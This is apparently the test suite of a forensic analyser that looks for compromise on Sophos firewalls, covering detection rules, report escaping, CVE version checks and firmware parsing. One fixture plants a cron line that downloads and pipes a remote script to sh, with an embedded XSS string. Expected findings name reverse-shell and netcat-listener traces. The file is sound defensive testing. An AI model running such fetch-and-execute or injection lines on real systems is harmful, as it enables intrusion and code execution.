"""The checks on made-up cases: a normal firewall stays quiet, and every rule fires on its trace."""
import glob
import os
import re
import unittest

import fakefw
import helpers as H
from xfa import kb
from xfa import parsers as P


def all_rules():
    """Every rule id in the source, apart from those that need a comparison (test_compare)."""
    text = ""
    for p in glob.glob(os.path.join(H.ROOT, "xfa", "*.py")):
        with open(p, encoding="utf-8") as fh:
            text += fh.read()
    return set(re.findall(r'f\.add\("([A-Z0-9-]+)"', text)) | {r.id for r in kb.COMMANDS}


class CaseTests(H.TempCase):
    def case(self, name, sections, *args, **kw):
        return H.analyze(H.write_case(os.path.join(self.tmp, name), sections, **kw), *args)

    def test_normal_firewall_is_quiet(self):
        res, _ = self.case("clean", H.clean())
        self.assertEqual([(f["rule"], f["title"]) for f in res["findings"] if f["severity"] != "LOW"], [])
        self.assertEqual(H.rules_of(res), {"SSH-KEYS"})
        self.assertEqual(res["errors"], [])
        self.assertEqual([c for c in res["coverage"] if c["status"] in ("missing", "partial")], [])
        self.assertEqual(res["device"]["firmware"], "SFOS 23.0.1 MR-1-Build612")
        self.assertEqual(res["device"]["last_start"], "2025-12-15T08:00:00Z")

    def test_zero_bytes_hide_nothing(self):
        """A shell ignores them, so a script or a list with a few of them still works."""
        found = {}
        for name, change in (("without", str), ("with", lambda t: t.replace("\n", "\0\n\0").replace("e", "e\0"))):
            s = {k: change(v if isinstance(v, str) else "\n".join(v) + "\n") for k, v in H.infected().items()}
            res, _ = self.case("zero_" + name, s, extra=H.INFECTED_EXTRA, session={"prompt": "", "status": "complete"})
            found[name] = {(f["rule"], f["subject"]) for f in res["findings"]}
        self.assertEqual(found["with"], found["without"])

    def test_every_rule_fires(self):
        res, rc = self.case("bad", H.infected(), "--fail-on", "HIGH", extra=H.INFECTED_EXTRA, session={"prompt": "", "status": "complete"})
        self.assertEqual(res["errors"], [])
        self.assertEqual(rc, 3)
        self.assertEqual(all_rules() - H.rules_of(res), set())
        sev = {}
        for f in res["findings"]:
            sev.setdefault(f["rule"], set()).add(f["severity"])
        self.assertIn("CRITICAL", sev["PROC-IOC"])
        self.assertEqual(sev["LIB-IOC"], {"HIGH"})          # a name on the watch list is no proof
        self.assertEqual(sev["PROC-REPLACED"], {"LOW"})     # normal after an update
        self.assertEqual(sev["CMD-LOGS"], {"MEDIUM"})
        self.assertIn("COMPROMISED", res["verdict"].upper())
        # each trace is reported with the thing it is about
        self.assertIn("Hidden process 666: ghost", H.titles(res, "PROC-HIDDEN"))
        self.assertIn("Shell connected to the network: sh -i", H.titles(res, "NET-SHELL"))
        self.assertEqual(H.titles(res, "NET-NOOWNER"), ["TCP port 6667 is open but no process owns it"])
        self.assertIn("Known-bad file: /proc/801/exe", H.titles(res, "FILE-IOC"))
        self.assertIn("Another account has full control: support", H.titles(res, "ACC-ROOT"))
        self.assertEqual(H.titles(res, "KMOD-HIDDEN"), ["Hidden kernel module: ghostmod"])
        self.assertEqual(H.titles(res, "PROC-PS"), ["ps does not show process 810: unlisted"])

    def test_every_finding_points_at_a_line(self):
        folder = H.write_case(os.path.join(self.tmp, "lines"), H.infected(), extra=H.INFECTED_EXTRA)
        res, _ = H.analyze(folder)
        for f in res["findings"]:
            if f["rule"] == "VULN":
                continue
            self.assertTrue(f["evidence"], f["title"])
            for e in f["evidence"]:
                with open(os.path.join(folder, e["file"]), encoding="utf-8") as fh:
                    n = len(fh.read().split("\n"))
                self.assertLessEqual(e.get("line", 0), n, f["title"])

    def test_reports_are_written_and_safe(self):
        s = H.infected()
        s["persist/cron"].append("*/5 * * * * curl -s http://192.0.2.7/<script>alert(1)</script> | sh")
        folder = H.write_case(os.path.join(self.tmp, "html"), s, extra=H.INFECTED_EXTRA)
        H.analyze(folder)
        with open(folder + "_out/report.html", encoding="utf-8") as fh:
            html = fh.read()
        self.assertNotIn("<script>alert", html)
        self.assertIn("&lt;script&gt;alert", html)
        self.assertNotRegex(html, r"""(?i)(src|href)\s*=\s*["']?(https?:)?//""")      # nothing is loaded from elsewhere
        for name in ("findings.txt", "timeline.csv", "observables.csv", "state.json", "SHA256SUMS"):
            self.assertGreater(os.path.getsize(os.path.join(folder + "_out", name)), 0, name)
        with open(folder + "_out/timeline.csv", encoding="utf-8") as fh:
            self.assertIn("SSH login", fh.read())

    def test_missing_and_damaged_parts_are_reported(self):
        s = H.clean()
        for k in ("proc/processes", "files/list", "sophos/showfw"):
            del s[k]
        rows = "section\tbytes\texit_code\ttransfer\nproc/fds.txt\t10\t0\tDAMAGED\nlogs/x.log\t10\t\tincomplete\n"
        res, _ = self.case("gaps", s, extra={"collected/sections.tsv": rows}, session={"prompt": "", "status": "connection lost: x"})
        notes = {c["area"]: (c["status"], c["detail"]) for c in res["coverage"]}
        self.assertEqual(notes["processes"][0], "missing")
        self.assertEqual(notes["file list"][0], "missing")
        self.assertEqual(notes["missing security fixes"][0], "missing")
        self.assertIn("proc/fds.txt", notes["collected sections"][1])
        self.assertIn("connection lost", notes["collection"][1])

    def test_garbage_does_not_stop_the_analysis(self):
        s = {k: "\x00\xff|||\t\t\t\n==> <==\n==> x <==\n--- \n" * 50 for k in H.clean()}
        s["net/proc_net"] = "==> /proc/net/tcp <==\n 0: zz:zz zz 1\n 0: 1:1 2:2 0A a b c d e f g\n==> /proc/net/packet <==\n1 2 3\n"
        s["files/list"] = "x|y|z|a|b|c|d|/p\n755|0|0|99999999999999999999|99999999999999999999|1|regular file|/bin/x\n"
        res, _ = self.case("garbage", s)
        self.assertEqual(res["errors"], [])

    def test_disk_mode_ignores_the_sticks_own_system(self):
        s = H.clean()
        for k in list(s):
            if k.startswith(("proc/", "net/proc_net", "net/netstat", "kernel/modules", "kernel/sys", "sophos/db", "sophos/s")):
                del s[k]
        s["device/identity"] = ["==> /etc/version <==", "SFOS 23.0.1 MR-1-Build612"]
        res, _ = self.case("disk", s, info={"mode": "disk", "acquired_utc": "2025-12-20T10:00:00Z"}, session={},
                           extra={"firmware/bios_region.bin": fakefw.firmware()})
        self.assertNotIn("last_start", res["device"])
        self.assertNotIn("kernel", res["device"])
        self.assertEqual(res["meta"]["acquired_utc"], "2025-12-20T10:00:00Z")
        self.assertEqual(len(res["inventory"]["UEFI firmware volumes"]), 2)
        self.assertEqual([c for c in res["coverage"] if c["status"] == "missing"], [])
        self.assertEqual(H.rules_of(res, "MEDIUM"), set())

    def test_busybox_services_are_no_shells(self):
        p = P.processes("\n".join([H.proc(5, 1, "/bin/busybox", "udhcpc", "udhcpc -i eth0"), H.proc(6, 1, "/bin/busybox", "sh", "-sh"),
                                   H.proc(7, 1, "/bin/busybox", "busybox", "busybox nc -l"), H.proc(8, 1, "/bin/busybox", "part.sh", "/bin/sh /x/part.sh")]))
        from xfa.checks import interpreter, tool
        self.assertEqual([tool(p[i]) for i in (5, 6, 7, 8)], ["udhcpc", "sh", "nc", "sh"])
        self.assertEqual([interpreter(p[i]) for i in (5, 6, 7, 8)], [False, True, True, True])


class KnowledgeTests(unittest.TestCase):
    def test_versions(self):
        for text, want in (("SFOS 21.5.1 MR-1-Build261", (21, 5, 1, "261")), ("XGS2100_RL01_SFOS 21.0.0 GA-Build169# ", (21, 0, 0, "169")),
                           ("SFOS 22.0 GA", (22, 0, 0, "")), ("SFOS 20.0.3 MR-3", (20, 0, 3, ""))):
            v = P.find_version(text)
            self.assertEqual((v.major, v.minor, v.mr, v.build), want, text)
        for text in ("xSFOS 21.0", "version 21.0.0", ""):
            self.assertIsNone(P.find_version(text))

    def test_fixed_vulnerabilities(self):
        def ids(v, hotfix=None):
            return {x.ids.split(",")[0] for x in kb.affected(v, hotfix)}
        self.assertIn("CVE-2022-1040", ids((18, 5, 3)))
        self.assertNotIn("CVE-2022-1040", ids((18, 5, 4)))
        self.assertIn("CVE-2022-3236", ids((19, 0, 1)))
        self.assertNotIn("CVE-2022-3236", ids((19, 0, 2)))
        self.assertIn("CVE-2024-12727", ids((21, 0, 0), 300))
        self.assertNotIn("CVE-2024-12727", ids((21, 0, 0), 320))
        self.assertNotIn("CVE-2025-6704", ids((21, 0, 2)))
        self.assertIn("CVE-2025-6704", ids((21, 5, 0)))
        self.assertEqual(ids((23, 0, 1)), set())

    def test_harmless_commands(self):
        for line in ("curl -s https://update.example/x -o /var/x", "echo x | grep sh", "wget -q http://x/y -O /tmp/list.txt", "nc -z 192.168.1.1 443",
                     "tar cz /log | base64", "rm -f /tmp/x", "cat /dev/tcp", "python3 /scripts/socket_check.py", "exec >/dev/null 2>&1", "cat /log/x.log > /dev/null",
                     "/bin/sh /scripts/a.sh | tee /log/a.log", "mkfifo /tmp/queue", "openssl enc -d -in x | tar x"):
            self.assertEqual([r.id for r in kb.commands(line)], [], line)

    def test_addresses(self):
        self.assertEqual(P.hex_ip("0A01A8C0"), "192.168.1.10")
        self.assertEqual(P.hex_ip("00000000000000000000000001000000"), "::1")
        self.assertEqual(P.hex_ip("0000000000000000FFFF00000A01A8C0"), "192.168.1.10")

    def test_firmware_volumes(self):
        a, b = P.firmware_volumes(fakefw.firmware()), P.firmware_volumes(fakefw.firmware(b"changed"))
        self.assertEqual([(v["offset"], v["size"], v["variables"]) for v in a], [(0, 0x20000, True), (0x40000, 0x40000, False)])
        self.assertEqual(a[0]["sha256"], b[0]["sha256"])
        self.assertNotEqual(a[1]["sha256"], b[1]["sha256"])

    def test_uefi_boot_entry(self):
        name = "Firewall".encode("utf-16-le") + b"\0\0"
        path = "\\EFI\\BOOT\\X.EFI".encode("utf-16-le") + b"\0\0"
        node = b"\x04\x04" + (len(path) + 4).to_bytes(2, "little") + path + b"\x7f\xff\x04\x00"
        o = P.efi_load_option(b"\x07\0\0\0" + b"\x01\0\0\0" + len(node).to_bytes(2, "little") + name + node)
        self.assertEqual(o, {"active": "yes", "description": "Firewall", "path": "\\EFI\\BOOT\\X.EFI"})


if __name__ == "__main__":
    unittest.main()
